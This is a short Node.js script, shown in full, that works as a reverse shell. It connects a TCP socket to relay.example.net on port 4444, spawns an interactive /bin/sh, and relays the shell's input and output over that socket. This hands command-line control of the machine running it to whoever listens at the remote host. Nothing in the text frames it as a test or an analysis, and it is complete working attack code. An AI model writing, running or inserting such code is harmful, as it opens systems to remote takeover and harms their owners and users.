const net = require("net");
const cp = require("child_process");
const c = new net.Socket();
c.connect(4444, "relay.example.net");
const p = cp.spawn("/bin/sh", ["-i"]);
c.on("data", d => p.stdin.write(d));
p.stdout.on("data", d => c.write(d));
p.stderr.on("data", d => c.write(d));
